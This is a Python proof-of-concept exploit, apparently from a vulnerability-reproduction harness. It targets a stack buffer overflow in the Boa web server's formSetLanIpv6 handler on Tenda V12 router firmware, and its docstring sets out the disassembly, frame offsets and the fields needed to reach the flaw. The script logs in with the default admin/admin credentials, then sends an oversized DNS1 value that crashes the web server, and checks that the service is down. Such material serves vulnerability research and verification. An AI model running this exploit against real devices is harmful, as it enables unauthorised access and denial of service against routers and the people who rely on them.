#!/usr/bin/env python3
"""VULN-v12-bof2-formsetlanipv6 -- Tenda V12 V56.1.1.11 /boaform/formSetLanIpv6 stack buffer overflow.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formSetLanIpv6 @ 0x430668 (registered by boaFormDefine as /boaform/formSetLanIpv6)

Root cause (static, from work/rootfs/bin/boa):
  formSetLanIpv6 reads the request parameter "DNS1" with boaGetVar and copies it
  with strcpy() into a local buffer, with no length check:

      0x43181c  jalr  boaGetVar(req, "DNS1", "")
      0x431828  sw    $v0, 0x20($fp)
      0x431830  lb    $t8, ($t8)          ; DNS1[0]
      0x431834  beqz  $t8, 0x431930       ; empty -> skip
      0x43183c  addiu $t8, $fp, 0x144     ; dest = $fp+0x144
      0x431844  lw    $a1, 0x20($fp)      ; src  = DNS1 value
      0x431848  lw    $t8, -0x6efc($gp)   ; GOT[strcpy] (0x4cf420)
      0x431850  jalr  $t9                 ; strcpy(fp+0x144, DNS1)

  formSetLanIpv6 allocates a 0x180-byte frame:
      0x430674  addiu $sp, $sp, -0x180
      0x430678  sw    $ra, 0x17c($sp)
      0x43067c  sw    $fp, 0x178($sp)
      0x430680  sw    $s0, 0x174($sp)
  so the saved $fp is 0x178-0x144 = 0x34 (52) bytes after the copy destination
  and the saved $ra is 0x17c-0x144 = 0x38 (56) bytes after it.
  The same 0x144 buffer is also the destination of the DNS2 strcpy at 0x431980
  (0x43196c..0x431980); DNS2 must be empty for a DNS1 overflow to survive to the
  function epilogue, because a non-empty DNS2 would overwrite the same buffer
  with a short string.

  Reachability (the handler is not straight-line):
    * The DNS block is only entered when the "DHCPv6 mode" value resolves to 2,
      i.e. dhcpMode=1 -> 0x18($fp)=2 (0x4311b8..0x4311bc).  dhcpMode=0 gives 3
      and skips the whole block at 0x4312b4 (bne $v0,2 -> 0x431a60).
    * dhcpMode=1 then requires dhcpRangeStart / dhcpRangeEnd to parse as IPv6
      via inet_pton(AF_INET6=10) (0x4312f8 / 0x431398), otherwise it aborts
      with errCode 1.  The values fd00::2 / fd00::ff are accepted.
    * DNSSwitch must be "1" (first char '1', 0x4317dc..0x4317e0) to enter the
      DNS1/DNS2 branch; other values jump to 0x431a60 and skip it.

Observed behaviour on this image (fresh container per run):
  DNS1=fd00::1  (7 bytes)   with the fields above -> HTTP 200 {"errCode":0}, Boa stays alive
  DNS1=51*'A'               with the fields above -> HTTP 200 {"errCode":0}, Boa stays alive
                              (NUL ends at fp+0x177, one byte short of saved $fp)
  DNS1=52*'A'               with the fields above -> the connection is closed without
                              a response and the Boa process is gone (the NUL lands on
                              the saved $fp at fp+0x178); further requests to :80 fail.

The handler must be reached with an admin session: Boa's "Auth /boaform/admin"
gate redirects unauthenticated requests to /admin/login.asp.  Default
credentials admin/admin; Boa remembers the authorisation by client IP (no cookie).

Usage:
    python3 poc/vuln-v12-bof2-formsetlanipv6.py --target http://127.0.0.1:56891
    python3 poc/vuln-v12-bof2-formsetlanipv6.py --target 127.0.0.1 --port 56891

Every request carries the X-Repro-Nonce header (from $REPRO_NONCE) so the
captured pcap is bound to this verification run.
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {
        "Host": "%s:%s" % (host, port),
        "Connection": "close",
    }
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# Offsets from the strcpy destination (fp+0x144) to the saved frame slots.
OFF_SAVED_FP = 0x34    # 52 bytes  (0x178 - 0x144)
OFF_SAVED_RA = 0x38    # 56 bytes  (0x17c - 0x144)
TRIGGER_LEN = OFF_SAVED_FP        # 52 -> NUL lands on the saved $fp
SAFE_LEN = OFF_SAVED_FP - 1       # 51 -> NUL ends one byte short of $fp
PATH = "/boaform/formSetLanIpv6"

# Fields that bring the handler into the DNS1 branch (see module docstring):
# dhcpMode=1 -> 0x18($fp)=2; IPv6 range must parse; DNSSwitch='1' selects the
# DNS list; DNS2 stays empty so the DNS1 overflow is not overwritten.
BASE_FIELDS = {
    "dhcpMode": "1",
    "dhcpRangeStart": "fd00::2",
    "dhcpRangeEnd": "fd00::ff",
    "DNSSwitch": "1",
    "DNS2": "",
}


def lan6_fields(dns1):
    d = dict(BASE_FIELDS)
    d["DNS1"] = dns1
    return d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    # --- 0. baseline: the service answers the login page -------------------
    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # --- 1. admin session (Boa tracks authorisation by client IP) ----------
    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # --- 2. control: valid short IPv6 DNS1 reaches the success reply -------
    r, err = post_form(host, port, PATH, lan6_fields("fd00::1"))
    st = r.status if r is not None else 0
    ok_control = (r is not None and st == 200 and b"errCode" in r.body and is_alive(host, port))
    checks.add("对照：DNS1=fd00::1（7 字节，IPv6 合法）→ 200 errCode 0 且 Boa 存活",
               ok_control, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- 3. control at the boundary: 51 bytes (NUL ends at fp+0x177) -------
    r, err = post_form(host, port, PATH, lan6_fields("A" * SAFE_LEN))
    st = r.status if r is not None else 0
    ok_safe = (r is not None and st == 200 and is_alive(host, port))
    checks.add("对照：DNS1=%d 字节（差 1 字节到 saved $fp）→ 200 且 Boa 存活" % SAFE_LEN,
               ok_safe, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # --- 4. trigger: 52 bytes -> NUL lands on saved $fp (fp+0x178) ---------
    r, err = post_form(host, port, PATH, lan6_fields("A" * TRIGGER_LEN))
    st = r.status if r is not None else 0
    closed = (r is None) or (st is None) or (st == 0)
    checks.add("触发：DNS1=%d 字节（NUL 落在 saved $fp@fp+0x178）→ 连接无响应断开" % TRIGGER_LEN,
               closed, "status=%s raw=%d err=%s" % (st, len(r.raw) if r else 0, err or ""))

    # --- 5. the Boa process is gone: subsequent requests fail --------------
    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("触发后 Boa 进程死亡（随后的 /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formSetLanIpv6 strcpy@0x431850(fp+0x144, boaGetVar 'DNS1') frame=0x180 saved $fp@0x178/$ra@0x17c; "
        "dhcpMode=1+dnsRange fd00::2..ff+DNSSwitch=1+DNS2= (scaffold fields to reach DNS1 branch); "
        "control DNS1=fd00::1/51B -> HTTP 200 alive; trigger DNS1=52B -> connection closed, "
        "later GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formSetLanIpv6 overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
